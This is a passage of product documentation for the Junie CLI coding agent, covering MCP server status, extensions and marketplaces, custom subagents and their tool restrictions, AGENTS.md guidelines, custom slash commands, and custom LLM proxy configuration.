* If the specified `callbackPort` is already in use, OAuth authorization fails immediately with the port and
  bind error instead of falling back to `62345`–`62364`.
* Custom ports outside `62345`–`62364` require `useHostedCallback = false` (the default); combining `useHostedCallback = true` with a port outside `62345`–`62364` fails OAuth before launching the browser. When `clientId` is
  not set and `callbackPort` is outside `62345`–`62364`, Junie skips Client ID Metadata Document discovery and
  falls back to Dynamic Client Registration (or requires an explicit `clientId`).

## List configured MCP servers

To list all configured MCP servers, as well as reconnect, disable/enable, modify,
or delete existing configurations, use the `/mcp` command. The list shows:

* MCP server name.
* Installation scope (project or user).
* Server status (Starting/Active/Inactive/Disabled/Failed/Authorization required/Approval required).

> Servers that are neither *Active* nor *Disabled* can be either *Inactive* or *Failed*.
>
> The *Inactive* status indicates that the server is correctly configured and enabled but is not currently running.
>
> The *Failed* status indicates that an error occurred while attempting to connect to the server,
> the server cannot be started or crashes while running.
> This could be due to invalid configuration, authentication failure, missing dependencies, or server's runtime crash.
> {title="MCP server statuses"}

Configuration for Junie-only MCP servers is stored in the `mcp.json` file at the following default locations:
* **Project scope (Junie only)**: `.junie/mcp/mcp.json` at the root of your project.
* **User scope (Junie only)**: `~/.junie/mcp/mcp.json` on your machine.

You can control where Junie searches for MCP configurations using the following command-line options:

| Option | Default | Description |
|---|---|---|
| `--mcp-default-locations` | `true` | Enable or disable adding MCP servers from default locations (per user / per project). |
| `--mcp-location <path>` | — | Additional folders where MCP servers should be found. Can be specified multiple times. |

## Enable or disable an MCP server

The MCP servers connected via MCP Installation Assistant or imported from the `mcp.json` file are enabled by default.

To disable a server, list all the configured servers with the `/mcp` command, select the necessary server,
and then select the **→ Disable** action. To enable a previously disabled server, use **→ Enable**.

## Reconnect to an MCP server

If an enabled server is *Failed* or *Inactive*, for example, after its connection dropped, you can retry the connection
in one step instead of disabling and re-enabling the server.
List all the configured servers with the `/mcp` command, select the necessary server,
and then select the **→ Reconnect** action. The action is not available for *Active*, *Starting*, or *Disabled* servers,
or for servers that Junie has not tried to start yet.
For servers with the *Authorization required* status, use **→ Authorize** instead.
For project-scoped servers with the *Approval required* status (for example, servers that Junie added during a chat, or newly added or modified server commands after `git pull` or in an unapproved branch worktree), review the command or URL and use **→ Approve** instead.

#### Extensions

<show-structure for="chapter" depth="3"/>

# Add and configure extensions

Extensions are reusable bundles that extend Junie CLI with project-specific or
domain-specific capabilities. A single extension can package any combination of:

* [Agent skills](Agent-Skills.md)
* [MCP servers](Junie-CLI-MCP-configuration.md)
* [Subagents](Junie-CLI-subagents.md)
* [Custom slash commands](Custom-slash-commands.md)
* [Guidelines](Guidelines-and-memory.md)
* [Hooks](Junie-CLI-hooks.md)

This makes extensions a convenient way to install a curated set of capabilities for a particular
technology stack (for example, an Android, Spring Boot, or SQL extension), share team-wide setups,
or distribute community-built integrations — without manually configuring each piece.

Run the `/extensions` slash command (aliases: `/plugin`, `/plugins`) to open the
extensions screen, where you can browse marketplaces, install, update and remove
extensions, and configure additional marketplaces.

## Marketplaces

Extensions are distributed via marketplaces. A marketplace exposes a manifest with a list of
available extensions and references to where their content is hosted. Junie CLI supports three
ways to host a marketplace:

* A git repository (GitHub, GitLab, self-hosted, any host).
* A local directory on your machine.
* A direct HTTP(S) URL pointing at a `marketplace.json` file.

Two manifest formats are supported in all three cases:

* The native Junie format at `.junie-extension/marketplace.json`.
* The [Claude plugin](https://docs.claude.com/) format at `.claude-plugin/marketplace.json`.

This means you can connect any Claude-compatible plugin marketplace to Junie CLI in addition to
Junie's native marketplaces.

### Built-in marketplace

Junie CLI ships with the official JetBrains marketplace pre-registered:

[https://github.com/JetBrains/junie-extensions](https://github.com/JetBrains/junie-extensions)

The marketplace contains a curated set of extensions maintained by the Junie team —
for example, extensions for Java, Kotlin, Android, Spring Boot, SQL, Redis, and others.

### Add a custom marketplace

To register an additional marketplace:

1. Run `/extensions` and switch to the **Marketplaces** tab.
2. Choose **Add marketplace** and provide one of the supported spec formats:

   | Spec | Recognized as |
   |------|---------------|
   | `https://github.com/owner/repo` | GitHub repository (clones locally) |
   | `owner/repo` | GitHub shorthand, expanded to `https://github.com/owner/repo` |
   | `git@github.com:owner/repo` | Git over SSH |
   | `https://gitlab.com/owner/repo` (or any other host) | Generic git repository |
   | `./relative/path`, `/abs/path`, `~/path`, `file:///…` | Local directory |
   | `https://example.com/marketplace.json` | Direct URL to a `marketplace.json` (HTTP-only, no clone). GitHub `/blob/` URLs are auto-rewritten to the raw form. |

   The source must contain either a `.junie-extension/marketplace.json` or a
   `.claude-plugin/marketplace.json` file at its root (for git / local sources). URL sources
   point directly at the manifest file.

3. Depending on the type, Junie CLI clones the repo, probes the local directory, or fetches the
   JSON, then lists its extensions in the catalog.

To remove a custom marketplace, select it in the **Marketplaces** tab and choose **Remove**.
The built-in JetBrains marketplace cannot be removed.

You can also drive the same actions inline via `/extensions <arg>`:

```text
/extensions marketplace add <spec>
/extensions marketplace remove
```

## Install an extension

1. Run `/extensions` to open the extensions screen.

2. Browse the catalog of available extensions across all registered marketplaces, or use search
   to find a specific extension.

3. Select an extension and choose the installation scope:

    * **Project scope**: the extension is enabled only in the current project. The reference is stored
      in `.junie/extensions.json` at the root of the project. This file can be checked into
      version control and shared with the team.

    * **User scope**: the extension is enabled across all projects on your machine. The reference is
      stored in `~/.junie/extensions/extensions.json` (or `%\USERPROFILE%\.junie\extensions\extensions.json` on Windows).

Extension content (skills, agents, commands, MCP configs, guidelines, hooks) is downloaded once into
the user-level cache directory `~/.junie/extensions/<marketplace>/<extension>/` and reused across
projects. Extensions from local-directory marketplaces are additionally refreshed on start when
their source changes — see [Automatic refresh for local marketplaces](#automatic-refresh-for-local-marketplaces).

You can also pass a raw trailing argument directly to the `/extensions` command, for example:

```text
/extensions install <extension-name>
```

Newly installed extensions become available within the running session — there is no need to
restart Junie CLI.

## Remove an extension

To uninstall an extension:

1. Run `/extensions` and switch to the **Installed** tab.
2. Select the extension and choose **Remove**.

The reference is removed from the corresponding `extensions.json` file. Cached content under
`~/.junie/extensions/` may be reused if the extension is reinstalled later.

## Update an extension

To pull the latest version of an installed extension, select it in the **Installed** tab and
choose **Update**.

Extensions from git and URL marketplaces are only updated this way — Junie CLI never replaces
their cached content on its own.

### Automatic refresh for local marketplaces

Extensions from a local-directory marketplace are copied into
`~/.junie/extensions/<marketplace>/<extension>/` when installed. On every start, Junie CLI
compares the source directory with that copy and reinstalls the extension automatically if the
source has changed. The comparison looks at the set of files, their sizes, and their modification
times, so a plain edit or an added / removed file is enough to trigger a refresh; an unchanged
source is left untouched.

Edits made to the source directory while a session is running are picked up on the next start,
or immediately via **Update** in the **Installed** tab.

Junie CLI records what was copied in a `.junie-source.json` file inside the extension's cache
directory. Do not edit it; deleting it forces a refresh on the next start.

## Where extensions are stored

| Location                                | Purpose                                                                                          |
|-----------------------------------------|--------------------------------------------------------------------------------------------------|
| `~/.junie/extensions/`                  | Base directory for cached extension content.                                                     |
| `~/.junie/extensions/extensions.json`   | User-scope configuration: extensions enabled for the current user across all projects.           |
| `~/.junie/extensions/marketplaces.json` | Registry for registered marketplace repositories and their sync status.                          |
| `.junie/extensions.json`                | Project-scope configuration: extensions enabled for the current project; can be committed to VCS. |
| `~/.junie/extensions/marketplaces/`     | Per-marketplace caches: git clones, local-dir caches, fetched `marketplace.json` files.          |

Both `extensions.json` files share the same format: a flat JSON object that maps a marketplace
identifier to the list of installed extensions for that marketplace. A typed `source` is stored
alongside so a teammate who pulls the project can auto-register the marketplace without
configuring it manually:

```json
{
  "github-JetBrains-junie-extensions": { "extensions": ["context7"] },
  "github-myorg-myrepo": {
    "url": "https://github.com/myorg/myrepo",
    "source": { "type": "git", "url": "https://github.com/myorg/myrepo" },
    "extensions": ["my-ext"]
  },
  "local-my-dir-abc12345": {
    "source": { "type": "local", "path": "/Users/me/my-marketplace" },
    "extensions": ["my-local-ext"]
  },
  "url-github-anthropics-knowledge-work-plugins-xxxxxxxxxx": {
    "source": { "type": "url", "url": "https://raw.githubusercontent.com/anthropics/knowledge-work-plugins/main/.claude-plugin/marketplace.json" },
    "extensions": ["some-ext"]
  }
}
```

The legacy `url` field is kept populated for git sources so older Junie versions can still
downgrade-read the config.

You can override the base directory with the following command-line option:

| Option                                 | Default              | Description                                                                                                                                              |
|----------------------------------------|----------------------|----------------------------------------------------------------------------------------------------------------------------------------------------------|
| `--extensions-default-location <path>` | `~/.junie/extensions` | Override the default extensions directory. Can also be set via the `JUNIE_EXTENSIONS_DEFAULT_LOCATION` environment variable. |

#### Subagents

# Custom subagents

<show-structure for="chapter" depth="3" />

Subagents in Junie extend the built-in logic of the main agent with task-specific instructions that define a tailored system 
prompt, tool restrictions, and usage of models and [agent skills](Agent-Skills.md).

When Junie CLI runs across a task that matches a subagent’s name and description, it delegates this task to that subagent. 
The subagent then works independently in its own context and returns the result to the main agent.

This page describes the [benefits of using custom subagents](#why-subagents), 
[how custom subagents are invoked](#how-junie-cli-uses-subagents), 
[adding your own subagents](#creating-a-custom-subagent) to Junie CLI, and what [built-in tools](#supported-tool-groups) 
are supported.

## Why subagents?

With subagents, Junie CLI can extend the capabilities to the main agent by delegating tasks to the most appropriate handler 
based on the nature of the request. Subagents let you:

* **Break down complex tasks** into focused, single-purpose chunks that the main agent can delegate 
while keeping the subagent's context out of the main conversation.
* **Tailor and reuse agent's behaviour for specific tasks** by defining coding standards, checklists, procedures, or 
agent skills to invoke and reusing these instructions across projects.
* **Optimize performance and costs** by using lightweight models for simple repetitive tasks, or predefined models for
    specific types of tasks.
* **Enforce tool restrictions** for specific types of tasks, such as restricting the agent to read-only operations 
for security auditing and reviews.

## How Junie CLI uses subagents

Junie CLI invokes subagents *automatically*, informing the user which subagent has started 
working on the task. In the TUI and ACP views, project and user custom subagents are shown as **personas** (for example, `Running persona changelog`) so you can distinguish them from Junie's built-in subagents.

The main agent discovers all available subagents, selects the relevant subagent by matching its [`name` and `description`](#frontmatter-fields) to the task at hand, 
runs it as a subtask, and brings the result back into the main session.

### Configure subagent usage

<primary-label ref="eap"/>

> This setting is currently in the [Early Access Program](Junie-CLI-EAP.md). To try it,
> [install the Early Access version](Junie-CLI-EAP.md#install-eap) of Junie CLI.

Use `/settings` → **Subagents** to choose the subagents model selection policy. The setting is saved in `~/.junie/settings.json`
and applies to new sessions.

| Mode | Behavior |
|------|----------|
| **SameModelOnly** | Junie CLI may use subagents only for independent work that can run in parallel and reduce elapsed time. Subagents use the same model as the main agent, except custom subagents that set `model` in their frontmatter. |
| **Auto** | Junie CLI may use SameModelOnly-style parallelism and may choose cheaper capable model tiers for suitable delegated work when it does not slow the session. Custom subagents never get a model tier: they use their frontmatter `model`, or the main agent's model when it is omitted. This is the default mode. |

The **Subagents** setting appears only when subagents are enabled in the current environment.

> Unlike [custom slash commands](Custom-slash-commands.md), custom subagents cannot be invoked manually 
> via slash commands. To run a custom agent directly as the session's main agent instead of waiting for automatic delegation, start Junie CLI with `--agent <name>` (or set `JUNIE_AGENT=<name>`).

### Run a custom agent standalone

Pass `--agent <name>` (or set `JUNIE_AGENT=<name>`) to run every regular prompt in the session through the named custom agent without consulting the task router:

```shell
junie --agent code-review-helper "Review my staged changes"
```

Standalone `--agent` sessions work in interactive TUI, headless (`--task` / positional task), and ACP modes with the following rules:

* **Classic session mode:** `--agent` locks the session to `Classic` mode and cannot be combined with `--agent-mode chat`.
* **Built-in commands still apply:** explicit built-in workflows such as `--review`, `/plan`, and direct shell commands still route to their dedicated built-in handlers.
* **Parameter precedence:** frontmatter `model`, `effort` / `reasoningLevel`, and `maxTurns` take precedence over `--model` (`JUNIE_MODEL`), `--effort` (`JUNIE_EFFORT`), and `--max-steps`, falling back to those flags and session defaults when omitted.
* **Unknown agent name:** if `<name>` does not match any discovered custom agent, the task fails immediately and lists the available agent names.

> If your project already has agent files from other tools (`.cursor/agents/`, `.claude/agents/`, or `.codex/agents/`),
> Junie CLI detects such files when opening the project and suggests importing them into Junie's `.junie/agents/` 
> directory automatically.
{title="Agent import"}

## Creating a custom subagent

Subagents are Markdown files with optional YAML metadata stored in the `.junie/agents/` or `.agents/` directory. For example, a simple
subagent file for a changelog assistant (`.junie/agents/changelog.md`) looks as follows:

```yaml
---
name: "changelog"
description: "Write a changelog entry for a PR"
---

You are a changelog assistant.

Given the PR title and description, produce a short changelog entry.
```

### File location

Junie CLI looks for custom subagent `*.md` files in the following locations:

* *Project scope:* `<projectRoot>/.junie/agents/`.
* *Project scope:* `<projectRoot>/.agents/`.
* *User scope:* `~/.junie/agents/` on macOS/Linux or `%\USERPROFILE%\.junie\agents\` on Windows.
* *User scope:* `~/.agents/` on macOS/Linux or `%\USERPROFILE%\.agents\` on Windows.

Junie CLI treats Markdown files in these directories and their immediate subdirectories as subagent definitions, except files in `skills/` directories. This includes frontmatterless files, so keep unrelated Markdown documents elsewhere.

### File format

Subagent files contain a Markdown prompt body and may use YAML frontmatter for metadata.

An example subagent file that uses the commonly used supported frontmatter fields looks as follows:

```markdown
---
description: "Review a change and propose a safe patch"
name: "code-review-helper"
tools: ["Read", "Grep", "Edit"]
disallowedTools: ["Bash", "WebSearch"]
mcpServers: ["github"]
model: "sonnet"
reasoningLevel: "high"
maxTurns: 20
skills: ["kotlin", "writerside"]
allowPromptArgument: true
---

You are a careful code reviewer.

Context:

- File: $path
- Focus area: $focus

Tasks:

1) Explain the issue concisely.
2) Propose a minimal fix.
3) If edits are needed, prepare a small patch.

If you need additional context, ask for it.
```

#### Frontmatter fields

| Field             | Type           | Required | Notes                                                                                                                                                                                                                                                                                                                                                                                                                                                                   |
|-------------------|----------------|----------|-------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------|
| `name`            | `String`       | no       | The subagent name. If missing, the file name without the `.md` or `.agent.md` extension is used. Uppercase letters are converted to lowercase and whitespace is replaced with hyphens (`-`). <br><br>After normalization, must match: `[a-z0-9][a-z0-9_-]*` (starts with a lowercase letter or digit, followed by lowercase letters, digits, hyphens, or underscores). |
| `description`     | `String`       | no       | The subagent description. Used by the main agent to decide when to delegate a task to this subagent. If omitted (or if the file has no YAML frontmatter), Junie CLI uses the first non-heading paragraph of the Markdown body, truncated to 1,024 characters. |
| `tools`           | `List<String>` | no       | An allowlist of built-in [tool groups](#supported-tool-groups). Also accepts a comma-separated string. If omitted or `["*"]`, all built-in tools are available. An empty list (`[]`) disables these groups without disabling MCP tools or skill-document loading when enabled. |
| `disallowedTools` | `List<String>` | no       | A denylist of [tool groups](#supported-tool-groups). Also accepts a comma-separated string. Applied after the `tools` filtering. |
| `mcpServers`      | `List<String>` | no       | If present and non-empty: an allowlist of MCP server names. Only tools from the listed servers are exposed to the subagent; all other configured MCP servers are hidden. An empty or omitted list keeps every configured MCP server available.                                                                                                                                                                                                                          |
| `model`           | `String`       | no       | Model for this subagent (if supported by your environment). Accepted values depend on your environment; to see the model names currently available in your setup, start Junie and use `/model`, or use a name accepted by the `--model` CLI flag. Some builds also support aliases like `sonnet`, `opus`, `grok`, and custom model profile IDs in the `custom:<profile-id>` format. The agent-only alias `small` selects the small model of the main agent's provider. Tier names such as `fast` or `premium` are not valid values. An unrecognized value is ignored with a warning in the log, and the main agent's model is used instead. See [Model, effort, and step limits](#model-effort-and-step-limits) and [Model selection](Junie-CLI-Model-selection.md). |
| `permissionMode`  | `String`       | no       | Permission mode applied to this subagent run. Allowed values: `default`, `acceptEdits`, `dontAsk`, `bypassPermissions`, `plan`. Defaults to `default`.                                                                                                                                                                                                                                                                                                                  |
| `reasoningLevel`  | `String`       | no       | Optional reasoning override for this subagent run. The `effort` key is accepted as an alias (and takes precedence if both are present). In most cases, use values such as `low`, `medium`, or `high`, but supported values can vary by model, so check the model's own documentation if in doubt. Junie maps the selected level to the provider-specific reasoning field for the effective model, including compatible custom model profiles. An unknown level makes Junie skip the whole agent file with a warning in the log; a known level that the effective model does not support makes the run fail with an error listing the supported levels. |
| `maxTurns`        | `Int`          | no       | Optional cap on the number of steps (turns) the subagent may take before it must finish. Must be a positive integer. When set, it overrides the default step limit for this subagent. When omitted, the main agent's step limit applies. |
| `skills`          | `List<String>` | no       | IDs/names of agent skills intended for this subagent. Currently, Junie reads this field but does not apply it: skills are neither preloaded nor restricted, and the subagent reads any skill available in the session on demand. |
| `allowPromptArgument` | `Boolean`  | no       | If `true`, Junie exposes an additional `$prompt` argument to the subagent prompt. When `$prompt` is not referenced explicitly in the prompt body, the delegated user request is appended automatically as `User Input: ...`.                                                                                                                                                                                                                                       |

#### Prompt body

In the prompt body, provide the instructions that define the agent's specialist persona, domain rules, workflow, and output format. Junie pairs this persona with its built-in file, search, shell, and engineering toolkit in both delegated subagent runs and standalone `--agent` sessions.

#### Tips 

* Make delegated work items as independent as possible.
* Ask for specific outputs (for example, “return file paths and the exact symbol names”).
* If you want to keep changes small, say so (“no refactors”, “touch at most one module”, “prefer config-only fix”).

### Model, effort, and step limits

The frontmatter `model`, `effort` / `reasoningLevel`, and `maxTurns` apply both when the main agent delegates to the subagent and when you run it with `--agent`:

* **Main agent choices are ignored:** the model tier and step limit that the main agent can request for delegated work do not apply to custom subagents.
* **Explicit model requests win over `model`:** if your environment lets the main agent pick exact models and you explicitly ask it to run a custom subagent on a specific model, that model replaces the frontmatter `model` for a new run, while the frontmatter `effort` still applies.
* **Continued runs keep their settings:** when the main agent sends a follow-up to a running or finished subagent, the frontmatter `model` and `effort` are applied again. A run that started on an explicitly requested model stays on that model.
* **Omitted fields are inherited:** without `model`, `effort`, or `maxTurns`, the subagent uses the main agent's model, reasoning level, and step limit.
* **Typos are silent in the session:** an unrecognized `model` only produces a warning in the log, and the subagent runs on the main agent's model. Check the log once after adding or editing an agent, or run it briefly with `junie --agent <name>` to confirm the model.
* **The model must be reachable:** a specific `model` is used as is, without falling back to the main agent's model. If your provider or API key cannot serve that model, the subagent run fails. Only the `small` alias falls back to the main agent's model when no small model is available.

## Supported tool groups

Custom subagents can define which tool groups are allowed (`tools`) or forbidden (`disallowedTools`) during task execution. 

If the `tools` field in the YAML frontmatter is present, non-empty, and does not contain `"*"`, **only the specified groups are allowed**,
with the rest being banned by default. There's no need to disallow them explicitly using the `disallowedTools` field. 

The `"*"` wildcard is supported only in `tools`, not in `disallowedTools`.

If `tools` is an empty list (`tools: []`), the subagent gets no tools from the built-in groups below but retains MCP tool access subject to `mcpServers` and existing permissions. Status, result, and MCP activation actions remain available, as does `agent_skill_read_doc` when skills are enabled and available. The palette is therefore not strictly MCP-only and differs from GitHub Copilot's empty-list semantics, which disable all tools.

There are two types of tools that can be either allowed or banned:

* **Built-in tool groups**.
* **Tools provided by MCP servers** (if available in your environment).

The built-in tool group labels are:

| Built-in tool group label | What it enables                                         |                               
|---------------------------|---------------------------------------------------------|
| `Read`                    | Read-only file viewing actions (open/scroll).           |
| `Bash`                    | Running shell commands in the local environment.        |
| `Glob`                    | Searching for files by path pattern (`glob`).           |
| `Grep`                    | Searching for text by regular expression (`grep`).      |
| `Write`                   | Creating new files.                                     |
| `Edit`                    | Modifying existing files (search/replace, multi-edit, apply patch, undo). | 
| `WebSearch`               | Searching the web or fetching URLs for up-to-date information. | 
| `WebFetch`                | Fetching content from a specific URL.                   |
| `AskUserQuestion`         | Asking the user for input or a choice.                  |

Exact group labels take precedence. Other spellings of group labels are accepted case-insensitively as aliases, except that `edit` (unlike exact `Edit`) enables both `Edit` and `Write`. For compatibility with [GitHub Copilot agent profiles](https://docs.github.com/en/copilot/reference/custom-agents-configuration#tool-aliases), Junie CLI also accepts these case-insensitive aliases and ignores unrecognized names:

* `execute`, `shell`, `powershell`: `Bash`.
* `read`, `notebookread`: `Read`.
* `edit`, `multiedit`, `notebookedit`: `Edit` and `Write`.
* `search`: `Glob` and `Grep`.
* `web`: `WebSearch` and `WebFetch`.

Example of a read-only subagent allowed to search for a text by regular expression:

```yaml
---
name: "symbol-finder"
description: "Find where a symbol is used and summarize"
tools: [ "Read", "Grep" ]
---
```

Inside a Git repository, `Glob` and `Grep` skip files ignored by `.gitignore`. Outside a Git repository, they scan the directory directly.

## Limitations

* **Results come back as a final summary:** delegated subagents and headless runs finish with a final summary rather than a conversational reply. Describe the expected result format in the prompt body.
* **`--resume` needs `--agent` again:** when you resume a session in a new Junie CLI process, pass `--agent <name>` (or set `JUNIE_AGENT`) again. Otherwise, new prompts go to the default main agent; only an interrupted turn continues on the custom agent.
* **No delegation from `--agent` sessions:** a custom agent running as the session's main agent cannot delegate work to other subagents.
* **`--system-prompt` is not passed to subagents:** it applies only to the session's main agent, including a custom agent started with `--agent`.

#### Guidelines and memory

# Guidelines and memory

<show-structure depth="3" for="chapter"/>

## Guidelines

Guidelines allow you to provide persistent, reusable context to the agent. Junie CLI reads guidelines 
from the `AGENTS.md` file and adds this context to every task it works on.

Additionally, Junie CLI checks for any guidelines or memory files from other AI agents when it opens the project
for the first time. If such files are detected, it will suggest importing the instructions into `.junie/AGENTS.md`.

### AGENTS.md

[AGENTS.md](https://agents.md/) is an open file format for guiding coding agents. It's a standard Markdown file 
with headings, lists, and plain text that the agents can parse to add to the prompt context. 

[//]: # (For user-defined instructions and project context, Junie CLI reads the `.junie/AGENTS.md` file at the root of your project.)

### How Junie CLI discovers guidelines

When Junie CLI starts a task, it looks for guidelines in the following order:

1. `.junie/AGENTS.md` file in the project root.
2. `AGENTS.md` file in the project root, combined with `.junie/playbook.md` and every `.junie/rules/*.md` file, if present.
3. `.junie/guidelines.md` file or `.junie/guidelines/` folder – Junie's legacy format for guidelines (still supported).

### Global guidelines {id="global-guidelines"}

In addition to project-level guidelines, Junie CLI also supports **global guidelines** from `~/.junie/AGENTS.md`.
On Windows, the global guidelines path is `&#37;USERPROFILE&#37;\.junie\AGENTS.md`.
This file lets you define personal preferences or organization-wide rules that apply to all your projects 
without duplicating them in every repository.

**How it works:**

- If only global or only project guidelines exist, Junie uses whichever is available — no extra annotations are added.
- If both global and project guidelines exist, Junie includes both and marks them clearly. 
  **Project-level guidelines always take precedence** over global ones when they conflict.
- If the global and project guidelines have identical content, Junie automatically deduplicates and uses the content only once.

<procedure title="Examples of guidelines">

An `AGENTS.md` file can include project-specific context such as tech stacks, conventions, or rules.
Providing this information helps Junie better understand your environment, avoid incompatible libraries,
and follow your project's specific architectural patterns.

Below are some examples of what you can include:

* **Quick-start checklist:**

```markdown
# A short bullet list of the most critical rules the agent must follow before doing anything

- [ ] Read this file and `README.md` before acting.
- [ ] Update `CHANGELOG.md` for user-facing changes.
```

* **Local development commands**:

```markdown
# A table or list of project-specific commands for install, lint, test, build, and span dev server

| Task                 | Command        |
|----------------------|----------------|
| Install dependencies | `pnpm install` |
| Start dev server     | `pnpm dev`     |
| Run unit tests       | `pnpm test`    |
```

* **Feature development and decision making:**

```markdown
# Feature development and decision making

- Make small, targeted changes instead of building for hypothetical future needs.
- If something is unclear, ask before making assumptions.
```

* **UI and architecture:**

```markdown
# UI and architecture guidelines

- Use existing design system components.
- Avoid inline styles.
- Follow current domain boundaries.
- Prefer extending existing services.
```

* **Security and data handling:**

```markdown
# Security and data handling

- Never log tokens or sensitive data.
- Sanitize all user input and use existing auth middleware.
```

* **Testing and contribution:**

```markdown
# Testing and contribution

- Add unit tests for new business logic.
- Keep changes minimal and avoid large refactors in feature tasks.
- Do not rename files without a valid technical reason.
```

* **Non-goals for agents:**

```markdown
# Explicit prohibitions what agents must NOT do 

- Do not bump major versions of core dependencies without a dedicated PR and discussion.
- Do not change database schema without a corresponding migration file.
```

For more technology-specific examples of guidelines with explanations, see the 
[junie-guidelines](https://github.com/JetBrains/junie-guidelines) catalog.
</procedure>


[//]: # (## Memory)

[//]: # ()
[//]: # (TBD)

#### Custom slash commands

# Custom slash commands

Junie CLI supports custom slash commands that you can create to quickly execute frequently used prompts or
repetitive tasks. Custom commands are added to the list of built-in slash commands that is shown when you type `/`.

[//]: # (![]&#40;custom-slash-command.png&#41;{width="706"})

To create a custom command:

1. Use `/commands` → `Create New Command` and provide the command name and description.

2. Select the command scope:
    * *Project-specific commands* are stored as Markdown files in the `.junie/commands` folder at your project’s root directory.
      You can commit this folder to version control to ensure that all team members can use it.
    * *User commands* are stored as Markdown files in the `~/.junie/commands` folder on your machine, making them
      available across all projects you open locally.

3. Enter and save the prompt.

To view, modify, or delete the added custom commands in interactive mode, use `/commands`.

In ACP clients, `/commands` lists the custom commands available in the session (name, description, source, arguments) and explains how to run them with `/name`. Create and edit still happen by editing the Markdown files above or by using the TUI `/commands` screen.

### Use arguments in the command prompt

You can use special keywords `$argumentName` in the prompt text to pass parameter values when invoking
the custom slash command.

For example, if you create a command named *explain* and set the prompt as `Explain the code in $file and suggest improvements`,
the `/explain` slash command should be used with the `file` argument when invoked as follows:

```
/explain file=src/main.kt
```
Argument values may be either unquoted or quoted with double or single quotes.

> A custom slash command will only be executed when all arguments from the command template are provided.
>
> Junie CLI shows inline hints for missing arguments. To autocomplete the missing argument name, use `Tab`.

By default, custom slash commands accept only the named arguments defined in the command template. Commands created
through the `/commands` wizard use this default.

To also accept free-form text the way [some built-in slash commands](Slash-commands.md#optional-text-as-arguments) do,
add `allowPromptArgument: true` to the command's YAML frontmatter. This exposes an additional `$prompt` argument:
you can reference `$prompt` explicitly in the prompt text, or, if you don't, any free text passed when invoking the
command is appended automatically as `User Input: ...`.

### Slash command file format

Each custom slash command is saved as a separate Markdown file. YAML frontmatter is optional; when it is omitted,
the file name supplies the command name and the first non-heading paragraph supplies its description, truncated to
1,024 characters.
Junie CLI treats Markdown files in command directories and their immediate subdirectories as command definitions, so
keep unrelated Markdown documents elsewhere.

For example, a file for the `/explain` command will be named `explain.md` and look as follows:


```markdown

---

description: Explains code in a given file

---


Explain the code in $file and suggest improvements.

```

#### Custom proxies

# Custom proxies

<primary-label ref="nightly"/>

Custom proxies let you route Junie's LLM traffic through a self-hosted or third-party proxy endpoint instead of the default JetBrains AI service.
This is useful when your organization runs its own inference gateway, needs to add custom authentication headers, or wants to use a private Ingrazzio-compatible deployment.

> This feature is currently in the [Early Access Program](Junie-CLI-EAP.md). To try it,
> [install the Early Access version](Junie-CLI-EAP.md#install-eap) of Junie CLI.

## About the Ingrazzio proxy {id="about-ingrazzio"}

Ingrazzio is JetBrains' internal proxy protocol that Junie uses to communicate with LLM providers.
The production Ingrazzio endpoint is `https://ingrazzio-cloud-prod.labs.jb.gg`.

When Junie connects through an Ingrazzio proxy, it uses the base URL to access several sub-endpoints:

- **LLM chat** — the base path handles streaming chat completion requests.
- **Web search** — the `/search` path provides web search capabilities.
- **URL extraction** — the `/extract` path fetches and extracts content from URLs.
- **Authentication** — the `/auth/test` and `/auth/reset` paths validate the token and license state.

When using the default JetBrains provider, Junie authenticates automatically via JetBrains Account (JBA).
When using a custom proxy, JBA authentication is bypassed — you must supply any required credentials (such as `Authorization: Bearer <token>`) through the proxy's `headers` field.
All the sub-endpoints above, including authentication, are routed through the selected proxy with those headers.

## Configure a proxy

Add a `proxies` array to your `config.json`. Each entry describes a named proxy endpoint:

```json
{
  "proxies": [
    {
      "name": "my-proxy",
      "kind": "Ingrazzio",
      "api-url": "https://ingrazzio-cloud-prod.labs.jb.gg",
      "headers": [
        "Authorization: Bearer <your-token>"
      ]
    }
  ]
}
```

### Proxy fields

| Field | Required | Description |
|---|---|---|
| `name` | Yes | A unique name for this proxy. Used to reference it from the `provider` field. |
| `kind` | No | The proxy protocol type. Defaults to `Ingrazzio` if omitted. See [Supported proxy kinds](#supported-proxy-kinds). |
| `api-url` | Yes | The base URL of the proxy endpoint. |
| `headers` | No | A list of extra HTTP headers to send with every request. Each entry uses the format `Header-Name: Header-Value`. |
| `available-models` | No | Model ids this proxy is allowed to serve (JetBrains `JBAIId` or provider model ids). See [Restricting the model list](#available-models). |

## Select a proxy as the active provider

To make Junie use a configured proxy, set the `provider` field to the proxy name:

```json
{
  "proxies": [
    {
      "name": "corp-proxy",
      "kind": "Ingrazzio",
      "api-url": "https://ingrazzio-cloud-prod.labs.jb.gg",
      "headers": [
        "Authorization: Bearer <your-token>"
      ]
    }
  ],
  "provider": "corp-proxy",
  "model": "sonnet"
}
```

You can also override the provider at runtime with the `--provider` CLI flag:

```bash
junie --provider corp-proxy
```

If neither `config.json`, `--model`, nor a saved `/model` pick names a model, Junie picks the default
from the models the proxy offers: the global default when the proxy serves it, otherwise the model behind the
`opus`, `gpt` or `gemini-flash` alias for an `Anthropic`, `OpenAI` or `Google` proxy, otherwise the first
non-deprecated model, then the first model in the list. Combined with [`available-models`](#available-models), this lets a gateway declare
what it serves without choosing the default itself.

When a proxy is selected as the provider, Junie does **not** use JetBrains AI authentication.
All authentication must be handled through the `headers` you configure on the proxy entry.

### Central auth-status display

The `provider` setting and `--provider` select a proxy by its `name`, not its URL or protocol kind.
When the selected proxy's name contains the word `Central` (case-insensitive), ACP auth status displays **JetBrains Air Gateway** with `kind: gateway` and no account identity or detail.
The current status is sent after successfully opening or restoring a session, even when the proxy is already ready; later changes update it without requiring a prompt.
For example, `Junie Central` and `corp-central-proxy` match; `decentralized` does not.
An unused proxy named Central does not affect the selected provider's status, and a logged-out proxy still reports **Not ready**.

This is a weak, display-only naming heuristic, not verification that the endpoint is Junie Central.
It does not inspect URLs, headers, protocol kinds, or backend responses and does not change routing or authentication.
Other selected proxies retain their proxy-name label and **Proxy** detail.

## Legacy: the INGRAZZIO_URL environment variable {id="ingrazzio-url-env"}

> `INGRAZZIO_URL` is a legacy compatibility mechanism (kept for existing AIR deployments) and will
> eventually be removed. Declare an `Ingrazzio` proxy in `config.json` instead.

Setting the `INGRAZZIO_URL` environment variable creates an implicit `Ingrazzio`-kind proxy named `ingrazzio-env` pointing at that URL — no `config.json` entry is required:

```bash
